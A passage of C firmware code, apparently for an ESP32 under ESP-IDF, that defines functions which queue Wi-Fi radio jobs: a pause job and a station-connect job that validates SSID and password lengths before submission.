        .arg_size = sizeof arg,
        .max_s = dur_s ? dur_s : MAINT_TIMEOUT_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pause(void)
{
    const radio_job_t job = {
        .name = "pause",
        .needs = WIFI_MODE_STA,
        .run = job_idle,
        .arg = NULL,
        .arg_size = 0,
        .max_s = 0,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_sta(const char *ssid, const char *pass, uint32_t timeout_s)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (pass != NULL && strlen(pass) > 63) {
        return ESP_ERR_INVALID_ARG;
    }
    struct sta_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    if (pass != NULL) {
        strlcpy(arg.pass, pass, sizeof arg.pass);
    }
    arg.timeout_s = timeout_s ? timeout_s : STA_TIMEOUT_S;
    const radio_job_t job = {
        .name = "sta",
        .needs = WIFI_MODE_STA,          // une connexion STA n'a pas besoin du SoftAP
        .run = job_sta,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = arg.timeout_s + 5,
    };
    return radio_submit(&job);
}
